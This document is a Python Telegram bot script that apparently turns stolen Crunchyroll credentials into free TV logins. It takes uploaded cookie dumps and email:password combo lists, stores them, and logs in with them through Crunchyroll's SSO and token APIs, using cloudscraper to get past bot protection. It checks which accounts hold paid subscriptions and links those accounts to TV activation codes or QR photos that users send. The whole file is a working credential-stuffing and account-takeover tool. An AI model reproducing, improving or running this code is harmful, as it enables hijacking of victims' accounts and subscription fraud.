#!/usr/bin/env python3
"""
HawkinsCrunchyroll_bot v3 — Zero-Scan Upload Animation + QR Code/Image TV Login + On-Demand Scanner
"""

import os
import re
import io
import sys
import json
import uuid
import time
import base64
import shutil
import hashlib
import zipfile
import asyncio
import logging
import threading
from pathlib import Path
from typing import Tuple, Optional, Dict
from urllib.parse import urlparse, parse_qs

import requests
import cloudscraper
import uvicorn
from fastapi import FastAPI
from telegram import Update
from telegram.ext import (
    Application,
    CommandHandler,
    MessageHandler,
    ContextTypes,
    filters,
)

requests.packages.urllib3.disable_warnings()

# ==============================================================================
# 1. CONFIGURATION & LOGGING
# ==============================================================================
BOT_TOKEN = os.environ.get("BOT_TOKEN", "YOUR_TELEGRAM_BOT_TOKEN_HERE").strip()
OWNER_ID = int(os.environ.get("OWNER_ID", "0"))

DEBUG = True
BASE_DIR = Path(__file__).resolve().parent
SAVED_POOL_DIR = BASE_DIR / "saved_cookies"
WORKING_POOL_DIR = BASE_DIR / "working_cookies"
DEAD_POOL_DIR = BASE_DIR / "dead_cookies"

for d in (SAVED_POOL_DIR, WORKING_POOL_DIR, DEAD_POOL_DIR):
    d.mkdir(parents=True, exist_ok=True)

LOG_FILE = BASE_DIR / "debug_tv.log"
logging.basicConfig(
    level=logging.DEBUG if DEBUG else logging.INFO,
    format="%(asctime)s [%(levelname)s] %(message)s",
    handlers=[
        logging.StreamHandler(sys.stdout),
        logging.FileHandler(LOG_FILE, encoding="utf-8"),
    ],
)
logging.getLogger("httpx").setLevel(logging.WARNING)
logging.getLogger("telegram").setLevel(logging.WARNING)
log = logging.getLogger("HawkinsCrunchyBot")

# Crunchyroll Endpoints
SSO_URL = "https://sso.crunchyroll.com/api/login"
TOKEN_URL = "https://beta-api.crunchyroll.com/auth/v1/token"
ME_URL = "https://beta-api.crunchyroll.com/accounts/v1/me"
SUBS_V4_URL = "https://beta-api.crunchyroll.com/subs/v4/accounts/{account_id}/subscriptions"
SUBS_3P_URL = "https://beta-api.crunchyroll.com/subs/v1/subscriptions/{external_id}/third_party_products"
TV_ENDPOINTS = [
    "https://beta-api.crunchyroll.com/auth/v1/device",
    "https://www.crunchyroll.com/auth/v1/device",
]

BASIC_AUTH_COOKIE = "Basic bm9haWhkZXZtXzZpeWcwYThsMHE6"
BASIC_AUTH_SSO = "Basic a21qN2ltaGp0X3E5MGxjYnp6c2o6"

SESSION = requests.Session()
ADAPTER = requests.adapters.HTTPAdapter(pool_connections=20, pool_maxsize=20, max_retries=0)
SESSION.mount("https://", ADAPTER)


# ==============================================================================
# 2. SMART PARSER (COOKIES & EMAIL:PASS)
# ==============================================================================
def parse_cookies_smart(content: str, filename: str = "") -> Dict[str, str]:
    cookies = {}
    for line in content.splitlines():
        line = line.strip()
        if not line or line.startswith(("#", "//")):
            if line.startswith("#HttpOnly_"):
                line = line[10:]
            else:
                continue
        parts = line.split("\t")
        if len(parts) >= 7 and parts[5].strip():
            cookies[parts[5].strip()] = parts[6].strip()
        elif len(parts) >= 2 and parts[0].strip():
            cookies[parts[0].strip()] = parts[1].strip()
        elif "=" in line and not line.startswith("{"):
            for pair in line.split(";"):
                if "=" in pair:
                    k, _, v = pair.strip().partition("=")
                    if k.strip() and v.strip():
                        cookies[k.strip()] = v.strip()

    if "etp_rt" not in cookies:
        for pat in [
            r'etp_rt[=\s]+([a-f0-9-]{36})',
            r'etp_rt["\']?\s*:\s*["\']([^"\']+)',
            r'rt_id["\']?\s*:\s*["\']([^"\']+)',
        ]:
            m = re.search(pat, content, re.IGNORECASE)
            if m and len(m.group(1).strip()) >= 20:
                cookies["etp_rt"] = m.group(1).strip()
                break

    jwt_match = re.search(r'etp_jwt[=\s":]+(eyJ[^\s;"\']+)', content)
    if jwt_match:
        jwt_val = jwt_match.group(1).strip()
        try:
            payload = jwt_val.split(".")[1]
            payload += "=" * (4 - len(payload) % 4)
            data = json.loads(base64.b64decode(payload))
            if data.get("rt_id") and "etp_rt" not in cookies:
                cookies["etp_rt"] = data["rt_id"]
            if data.get("device_id") and "device_id" not in cookies:
                cookies["device_id"] = data["device_id"]
        except Exception:
            pass

    uuid_pat = r'\b([a-f0-9]{8}-[a-f0-9]{4}-[a-f0-9]{4}-[a-f0-9]{4}-[a-f0-9]{12})\b'
    if "etp_rt" not in cookies and filename:
        m = re.search(uuid_pat, filename, re.IGNORECASE)
        if m:
            cookies["etp_rt"] = m.group(1)
    if "etp_rt" not in cookies:
        matches = re.findall(uuid_pat, content, re.IGNORECASE)
        if matches:
            cookies["etp_rt"] = matches[0]

    return cookies


def extract_combos_from_text(content: str) -> list:
    combos = []
    for line in content.splitlines():
        line = line.strip()
        if not line or line.startswith("#") or "\t" in line:
            continue
        clean_part = line.split("|")[0].strip()
        if re.match(r'^[\w\.-]+@[\w\.-]+\.\w+:[^\s]+$', clean_part):
            em, _, pw = clean_part.partition(":")
            combos.append((em.strip(), pw.strip()))
    return combos


def save_uploaded_bytes(filename: str, raw_bytes: bytes) -> Dict[str, int]:
    """Zero-Scan Save: Bina API check kiye cookies aur email:pass save karta hai."""
    saved_cookies = 0
    saved_combos = 0
    skipped = 0
    valid_exts = (".txt", ".lce", ".json")

    existing_names = {
        p.name for p in list(SAVED_POOL_DIR.glob("*.txt")) + list(WORKING_POOL_DIR.glob("*.txt"))
    }

    def _is_duplicate(tag: str) -> bool:
        return any(tag in name for name in existing_names)

    def _store_text_blob(name: str, raw_text: str):
        nonlocal saved_cookies, saved_combos, skipped
        parsed = parse_cookies_smart(raw_text, name)
        etp = parsed.get("etp_rt")
        if etp:
            short_id = etp[:12]
            if _is_duplicate(short_id):
                skipped += 1
                return
            clean_name = re.sub(r'[<>:"/\\|?*\x00-\x1f]', "_", Path(name).stem)
            out_name = f"ck_{clean_name}_{short_id}.txt"
            (SAVED_POOL_DIR / out_name).write_text(raw_text, encoding="utf-8")
            existing_names.add(out_name)
            saved_cookies += 1
            return

        combos = extract_combos_from_text(raw_text)
        if combos:
            for em, pw in combos:
                tag = hashlib.md5(em.lower().encode()).hexdigest()[:10]
                if _is_duplicate(tag):
                    skipped += 1
                    continue
                safe_em = re.sub(r'[^a-zA-Z0-9]', '_', em.split("@")[0])
                out_name = f"acc_{safe_em}_{tag}.txt"
                (SAVED_POOL_DIR / out_name).write_text(f"{em}:{pw}", encoding="utf-8")
                existing_names.add(out_name)
                saved_combos += 1
            return

        skipped += 1

    if filename.lower().endswith(".zip"):
        with zipfile.ZipFile(io.BytesIO(raw_bytes), "r") as zf:
            for member in zf.namelist():
                if member.lower().endswith(valid_exts) and not member.startswith("__MACOSX"):
                    content = zf.read(member).decode("utf-8", errors="ignore")
                    _store_text_blob(os.path.basename(member), content)
    else:
        content = raw_bytes.decode("utf-8", errors="ignore")
        _store_text_blob(filename, content)

    return {
        "saved_cookies": saved_cookies,
        "saved_combos": saved_combos,
        "skipped": skipped,
        "unchecked": len(list(SAVED_POOL_DIR.glob("*.txt"))),
        "working": len(list(WORKING_POOL_DIR.glob("*.txt"))),
    }


# ==============================================================================
# 3. ON-DEMAND LIVE CHECKER (Runs ONLY when user triggers /tv or /scan)
# ==============================================================================
def verify_subscription_with_token(access_token: str, account_id: str, ua: str) -> Tuple[bool, Optional[Dict], str]:
    auth_headers = {"Authorization": f"Bearer {access_token}", "User-Agent": ua, "Accept": "application/json"}
    r_me = SESSION.get(ME_URL, headers=auth_headers, timeout=10)
    if r_me.status_code != 200:
        return False, None, f"ME_HTTP_{r_me.status_code}"

    me = r_me.json()
    email = me.get("email", "unknown")
    ext_id = me.get("external_id", "")

    r_sub = SESSION.get(SUBS_V4_URL.format(account_id=account_id), headers=auth_headers, timeout=12)
    if r_sub.status_code == 200:
        subs = r_sub.json().get("subscriptions") or []
        if subs:
            cur = next((s for s in subs if s.get("current")), subs[0])
            plan = cur.get("plan") or {}
            nxt = cur.get("nextRenewalDate") or ""
            expiry = nxt.split("T")[0] if nxt else "N/A"
            if not cur.get("onHold") and not plan.get("onHold"):
                tier = plan.get("tier") or {}
                plan_name = tier.get("text") or tier.get("value") or "Premium"
                return True, {"email": email, "plan": plan_name, "expiry": expiry}, "VALID_V4"

    if ext_id:
        r_3p = SESSION.get(SUBS_3P_URL.format(external_id=ext_id), headers=auth_headers, timeout=10)
        if r_3p.status_code == 200:
            items = r_3p.json().get("items") or []
            if items:
                item = items[0]
                prod = item.get("product") or {}
                plan_name = prod.get("name") or item.get("name") or "Channel Sub"
                expiry = (item.get("expiration_date") or "")[:10] or "N/A"
                return True, {"email": email, "plan": plan_name, "expiry": expiry}, "VALID_3P"

    return False, None, f"FREE_ACCOUNT ({email})"


def check_pool_item_live(file_path: Path) -> Tuple[bool, Optional[Dict], str]:
    filename = file_path.name
    content = file_path.read_text(encoding="utf-8", errors="ignore").strip()
    ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:128.0) Gecko/20100101 Firefox/128.0"

    # Case A: Email:Password
    if filename.startswith("acc_") or (":" in content and "etp_rt" not in content and "\t" not in content):
        em, _, pw = content.split("|")[0].strip().partition(":")
        dev_id = str(uuid.uuid4())
        sso_payload = json.dumps(
            {"email": em.strip(), "password": pw.strip(), "recaptchaToken": "", "eventSettings": {}},
            separators=(",", ":"),
        )
        aws_hash = hashlib.sha256(sso_payload.encode()).hexdigest()
        sso_headers = {
            "User-Agent": ua,
            "x-amz-content-sha256": aws_hash,
            "Content-Type": "application/json",
            "Accept": "*/*",
            "Origin": "https://sso.crunchyroll.com",
            "Referer": "https://sso.crunchyroll.com/login",
        }
        scraper = cloudscraper.create_scraper(browser={"browser": "chrome", "platform": "windows", "mobile": False})
        try:
            r1 = scraper.post(SSO_URL, data=sso_payload.encode(), headers=sso_headers, timeout=15)
            if '"invalid_credentials"' in r1.text or r1.status_code in (401, 403):
                return False, None, "INVALID_CREDENTIALS"
            if r1.status_code == 429:
                return False, None, "SSO_RATE_LIMITED_429"

            token_headers = {
                "User-Agent": ua,
                "Authorization": BASIC_AUTH_SSO,
                "Content-Type": "application/x-www-form-urlencoded",
                "Etp-Anonymous-Id": dev_id,
                "Origin": "https://www.crunchyroll.com",
                "Referer": "https://www.crunchyroll.com/",
            }
            token_body = f"grant_type=etp_rt_cookie&device_id={dev_id}&device_type=Firefox%20on%20Windows"
            r2 = scraper.post(TOKEN_URL, data=token_body.encode(), headers=token_headers, timeout=15)
            if r2.status_code != 200:
                return False, None, f"COMBO_TOKEN_HTTP_{r2.status_code}"

            tok_json = r2.json()
            access_token = tok_json.get("access_token")
            account_id = tok_json.get("account_id")
            if not access_token or not account_id:
                return False, None, "COMBO_NO_TOKEN"

            ok, sub_info, rsn = verify_subscription_with_token(access_token, account_id, ua)
            if not ok:
                return False, None, rsn

            sub_info.update({
                "access_token": access_token,
                "device_id": dev_id,
                "cookies": scraper.cookies.get_dict(),
                "type": "Email:Pass",
            })
            return True, sub_info, rsn
        except Exception as e:
            return False, None, f"COMBO_ERR: {str(e)[:40]}"

    # Case B: Cookie
    jar = parse_cookies_smart(content, filename)
    etp = jar.get("etp_rt")
    if not etp:
        return False, None, "NO_ETP_RT"

    dev_id = jar.get("device_id") or str(uuid.uuid4())
    headers = {
        "User-Agent": ua,
        "Accept": "application/json, text/plain, */*",
        "Authorization": BASIC_AUTH_COOKIE,
        "Etp-Anonymous-Id": dev_id,
        "Origin": "https://www.crunchyroll.com",
        "Referer": "https://www.crunchyroll.com/",
        "Content-Type": "application/x-www-form-urlencoded",
    }
    data = f"device_id={dev_id}&device_type=Firefox%20on%20Windows&grant_type=etp_rt_cookie"
    slim_cookies = {"etp_rt": etp}
    if "device_id" in jar:
        slim_cookies["device_id"] = jar["device_id"]

    try:
        r_tok = SESSION.post(TOKEN_URL, headers=headers, data=data, cookies=slim_cookies, timeout=10)
        if r_tok.status_code != 200:
            return False, None, f"TOKEN_HTTP_{r_tok.status_code}"

        tok_json = r_tok.json()
        access_token = tok_json.get("access_token")
        account_id = tok_json.get("account_id")
        if not access_token or not account_id:
            return False, None, "NO_ACCESS_TOKEN"

        ok, sub_info, rsn = verify_subscription_with_token(access_token, account_id, ua)
        if not ok:
            return False, None, rsn

        sub_info.update({
            "access_token": access_token,
            "device_id": dev_id,
            "cookies": slim_cookies,
            "type": "Cookie",
        })
        return True, sub_info, rsn
    except Exception as e:
        return False, None, f"COOKIE_ERR: {str(e)[:40]}"


# ==============================================================================
# 4. QR CODE DECODER & TV ACTIVATOR
# ==============================================================================
def extract_tv_code(raw_input: str) -> str:
    raw_input = raw_input.strip()
    if "code=" in raw_input.lower():
        parsed = urlparse(raw_input)
        qs = parse_qs(parsed.query)
        code_list = qs.get("code") or qs.get("CODE")
        if code_list:
            return re.sub(r'[^A-Z0-9]', '', code_list[0].upper())
    return re.sub(r'[^A-Z0-9]', '', raw_input.upper())


def decode_qr_from_image_bytes(img_bytes: bytes) -> Optional[str]:
    """TV screen ki QR photo se URL/Code decode karta hai."""
    try:
        resp = SESSION.post(
            "https://api.qrserver.com/v1/read-qr-code/",
            files={"file": ("tv_qr.jpg", img_bytes, "image/jpeg")},
            timeout=12,
        )
        if resp.status_code == 200:
            data = resp.json()
            qr_text = data[0]["symbol"][0].get("data")
            if qr_text:
                log.info(f"[QR-DECODE] Decoded QR text: {qr_text}")
                return qr_text
    except Exception as e:
        log.error(f"[QR-DECODE] Failed: {e}")
    return None


def activate_tv_code(acc_info: Dict, raw_code_input: str) -> Tuple[bool, Dict]:
    clean_code = extract_tv_code(raw_code_input)
    anon_id = acc_info.get("device_id") or str(uuid.uuid4())
    access_token = acc_info["access_token"]
    cookies = acc_info.get("cookies") or {}

    debug_info = {"code": clean_code, "anon_id": anon_id, "attempts": [], "error": None}
    if len(clean_code) < 5:
        debug_info["error"] = "Invalid TV code length"
        return False, debug_info

    headers = {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:128.0) Gecko/20100101 Firefox/128.0",
        "Accept": "application/json, text/plain, */*",
        "Accept-Language": "en-US,en;q=0.9",
        "Authorization": f"Bearer {access_token}",
        "Content-Type": "application/json",
        "Origin": "https://www.crunchyroll.com",
        "Referer": f"https://www.crunchyroll.com/activate?code={clean_code}&device=Android%20TV",
        "ETP-Anonymous-Id": anon_id,
    }

    for url in TV_ENDPOINTS:
        try:
            resp = SESSION.post(url, headers=headers, cookies=cookies, json={"user_code": clean_code}, timeout=15)
            body_preview = resp.text[:300]
            log.info(f"[TV-DEBUG] POST {url} | Code: {clean_code} | HTTP {resp.status_code} | Body: {body_preview}")
            debug_info["attempts"].append({"url": url, "status": resp.status_code, "body": body_preview})

            if resp.status_code in (200, 204):
                if '"error"' in body_preview.lower() or '"invalid' in body_preview.lower():
                    debug_info["error"] = f"Rejected: {body_preview}"
                    continue
                return True, debug_info

            debug_info["error"] = f"HTTP {resp.status_code}: {body_preview}"
        except Exception as e:
            debug_info["error"] = str(e)

    return False, debug_info


def activate_tv_from_pool(raw_code_input: str) -> Dict:
    pool_files = sorted(WORKING_POOL_DIR.glob("*.txt")) + sorted(SAVED_POOL_DIR.glob("*.txt"))
    clean_code = extract_tv_code(raw_code_input)

    if not pool_files:
        return {
            "success": False,
            "message": "⚠️ Pool khaali hai! Pehle cookies ya `email:pass` wali `.txt`/`.zip` file bhejein.",
            "debug": {"error": "Empty pool"},
        }

    scanned = 0
    for fp in pool_files:
        scanned += 1
        is_valid, acc_info, reason = check_pool_item_live(fp)

        if not is_valid:
            shutil.move(str(fp), str(DEAD_POOL_DIR / fp.name))
            continue

        if fp.parent == SAVED_POOL_DIR:
            shutil.move(str(fp), str(WORKING_POOL_DIR / fp.name))

        tv_ok, tv_debug = activate_tv_code(acc_info, clean_code)
        if tv_ok:
            return {
                "success": True,
                "message": (
                    f"🎉 **TV Activated Successfully!**\n\n"
                    f"📺 **Code:** `{clean_code}`\n"
                    f"📧 **Account:** `{acc_info['email']}` (`{acc_info['type']}`)\n"
                    f"💎 **Plan:** `{acc_info['plan']}` (Exp: `{acc_info['expiry']}`)\n"
                    f"🔍 **Scanned on Demand:** `{scanned}`"
                ),
                "debug": tv_debug,
            }

        if any(a.get("status") in (400, 404) for a in tv_debug.get("attempts", [])):
            return {
                "success": False,
                "message": (
                    f"❌ **TV Code Invalid ya Expire ho gaya hai!**\n"
                    f"🛠 **Debug:** `{tv_debug.get('error')}`\n"
                    f"💡 _TV screen par QR/Code change mat karein, fresh code bhejein._"
                ),
                "debug": tv_debug,
            }

    return {
        "success": False,
        "message": f"❌ Saari `{scanned}` entries check ho gayin, koi valid account link nahi ho paya.",
        "debug": {"error": "Exhausted pool"},
    }


# ==============================================================================
# 5. TELEGRAM BOT HANDLERS (Animation + QR Support + On-Demand Scan)
# ==============================================================================
def is_authorized(user_id: int) -> bool:
    return OWNER_ID == 0 or user_id == OWNER_ID


async def cmd_start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    unchecked = len(list(SAVED_POOL_DIR.glob("*.txt")))
    working = len(list(WORKING_POOL_DIR.glob("*.txt")))
    dead = len(list(DEAD_POOL_DIR.glob("*.txt")))

    msg = (
        "🍿 **Hawkins Crunchyroll TV Bot v3**\n\n"
        f"📦 **Unchecked Pool:** `{unchecked}`\n"
        f"✅ **Verified Live:** `{working}`\n"
        f"💀 **Dead Moved:** `{dead}`\n\n"
        "**Kaise Use Karein:**\n"
        "1️⃣ `.zip` ya `.txt` bhejein (Cookies **ya** `email:pass`) → **Zero-Scan Save**\n"
        "2️⃣ TV login ke liye teeno mein se kuch bhi bhejein:\n"
        "   • `/tv L8WK4J`\n"
        "   • Seedha QR URL (`https://www.crunchyroll.com/activate?code=...`)\n"
        "   • TV ke **QR Code ki Photo** seedha chat mein bhej dein!\n"
        "3️⃣ `/stats` → Pool count dekhein | `/debug` → Last API log dekhein"
    )
    await update.message.reply_text(msg, parse_mode="Markdown")


async def cmd_stats(update: Update, context: ContextTypes.DEFAULT_TYPE):
    all_saved = list(SAVED_POOL_DIR.glob("*.txt"))
    ck_count = sum(1 for f in all_saved if f.name.startswith("ck_"))
    acc_count = sum(1 for f in all_saved if f.name.startswith("acc_"))
    working = len(list(WORKING_POOL_DIR.glob("*.txt")))
    dead = len(list(DEAD_POOL_DIR.glob("*.txt")))

    await update.message.reply_text(
        f"📊 **Pool Status (Zero-Scan Storage)**\n\n"
        f"🍪 **Unchecked Cookies:** `{ck_count}`\n"
        f"🔑 **Unchecked Email:Pass:** `{acc_count}`\n"
        f"✅ **Verified Live:** `{working}`\n"
        f"💀 **Dead:** `{dead}`",
        parse_mode="Markdown",
    )


async def cmd_tv(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.args:
        await update.message.reply_text("⚠️ TV Code ya QR Link bhejein! Example: `/tv L8WK4J`", parse_mode="Markdown")
        return

    raw_code = context.args[0].strip()
    clean_code = extract_tv_code(raw_code)
    status_msg = await update.message.reply_text(
        f"🔍 Pool se live account scan karke `{clean_code}` activate kar raha hoon...",
        parse_mode="Markdown",
    )
    result = await asyncio.to_thread(activate_tv_from_pool, raw_code)
    await status_msg.edit_text(result["message"], parse_mode="Markdown")


async def cmd_debug(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not LOG_FILE.exists():
        await update.message.reply_text("Abhi koi debug log nahi hai.")
        return
    lines = LOG_FILE.read_text(encoding="utf-8", errors="ignore").splitlines()[-15:]
    text = "\n".join(lines) or "Log empty"
    await update.message.reply_text(f"🛠 **Last Debug Logs:**\n```\n{text[-3500:]}\n```", parse_mode="Markdown")


async def handle_document(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_authorized(update.effective_user.id):
        await update.message.reply_text("⛔ Sirf Owner upload kar sakta hai.")
        return

    doc = update.message.document
    fname = doc.file_name or "upload.txt"
    if not fname.lower().endswith((".txt", ".zip", ".json", ".lce")):
        await update.message.reply_text("⚠️ Sirf `.txt`, `.zip`, `.json`, ya `.lce` file bhejein.")
        return

    # Upload Animation Frames
    anim_msg = await update.message.reply_text(
        f"📥 **Uploading `{fname}`...**\n`[██░░░░░░░░] 20%` — Downloading file...",
        parse_mode="Markdown",
    )
    tg_file = await doc.get_file()
    raw_bytes = await tg_file.download_as_bytearray()

    await anim_msg.edit_text(
        f"📦 **Extracting `{fname}`...**\n`[██████░░░░] 60%` — Parsing Cookies & ID:Pass (No API Scan)...",
        parse_mode="Markdown",
    )
    await asyncio.sleep(0.4)

    res = await asyncio.to_thread(save_uploaded_bytes, fname, bytes(raw_bytes))

    await anim_msg.edit_text(
        f"💾 **Saving to Pool...**\n`[█████████░] 90%` — Finalizing storage...",
        parse_mode="Markdown",
    )
    await asyncio.sleep(0.3)

    total_added = res["saved_cookies"] + res["saved_combos"]
    total_pool = res["unchecked"] + res["working"]

    await anim_msg.edit_text(
        f"✅ **Upload Complete! (Zero-Scan)**\n`[██████████] 100%`\n\n"
        f"🍪 **Cookies Saved:** `{res['saved_cookies']}`\n"
        f"🔑 **ID:Pass Saved:** `{res['saved_combos']}`\n"
        f"➕ **Total Added Now:** `{total_added}`\n"
        f"⏭ **Skipped (Duplicate/Empty):** `{res['skipped']}`\n"
        f"📦 **Total Pool Ready:** `{total_pool}`\n\n"
        f"💡 _Scan abhi nahi hua hai — jab aap `/tv` ya QR bhejenge tab live scan hoga._",
        parse_mode="Markdown",
    )


async def handle_qr_photo(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Agar user TV ke QR Code ki photo bheje toh scan karke TV activate karega."""
    photo = update.message.photo[-1]
    status_msg = await update.message.reply_text("📷 **QR Code scan kar raha hoon...**", parse_mode="Markdown")

    tg_file = await photo.get_file()
    img_bytes = await tg_file.download_as_bytearray()

    qr_text = await asyncio.to_thread(decode_qr_from_image_bytes, bytes(img_bytes))
    if not qr_text:
        await status_msg.edit_text(
            "❌ **QR Code read nahi ho paya!**\nPhoto clear aur seedhi kheench kar bhejein, ya `/tv CODE` likhein.",
            parse_mode="Markdown",
        )
        return

    clean_code = extract_tv_code(qr_text)
    await status_msg.edit_text(
        f"✅ **QR Detected:** `{clean_code}`\n🔍 Pool se live account scan karke TV activate kar raha hoon...",
        parse_mode="Markdown",
    )

    result = await asyncio.to_thread(activate_tv_from_pool, qr_text)
    await status_msg.edit_text(result["message"], parse_mode="Markdown")


async def handle_qr_url_text(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Agar user seedha QR ka link paste kare (https://www.crunchyroll.com/activate?code=...)"""
    text = (update.message.text or "").strip()
    if "crunchyroll.com/activate" in text.lower() and "code=" in text.lower():
        clean_code = extract_tv_code(text)
        status_msg = await update.message.reply_text(
            f"🔗 **QR Link Detected:** `{clean_code}`\n🔍 Pool se live account scan karke TV activate kar raha hoon...",
            parse_mode="Markdown",
        )
        result = await asyncio.to_thread(activate_tv_from_pool, text)
        await status_msg.edit_text(result["message"], parse_mode="Markdown")


# ==============================================================================
# 6. HEALTHCHECK WEB SERVER & MAIN
# ==============================================================================
web_app = FastAPI()


@web_app.get("/")
def health():
    return {"status": "running", "bot": "HawkinsCrunchyroll_bot_v3"}


def run_health_server():
    port = int(os.environ.get("PORT", 8080))
    uvicorn.run(web_app, host="0.0.0.0", port=port, log_level="warning")


def main():
    if not BOT_TOKEN or BOT_TOKEN == "YOUR_TELEGRAM_BOT_TOKEN_HERE":
        log.error("❌ BOT_TOKEN missing!")
        sys.exit(1)

    threading.Thread(target=run_health_server, daemon=True).start()

    log.info("🚀 Starting HawkinsCrunchyroll_bot v3...")
    app = Application.builder().token(BOT_TOKEN).build()

    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("stats", cmd_stats))
    app.add_handler(CommandHandler("tv", cmd_tv))
    app.add_handler(CommandHandler("debug", cmd_debug))
    app.add_handler(MessageHandler(filters.Document.ALL, handle_document))
    app.add_handler(MessageHandler(filters.PHOTO, handle_qr_photo))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_qr_url_text))

    app.run_polling(drop_pending_updates=True)


if __name__ == "__main__":
    main()
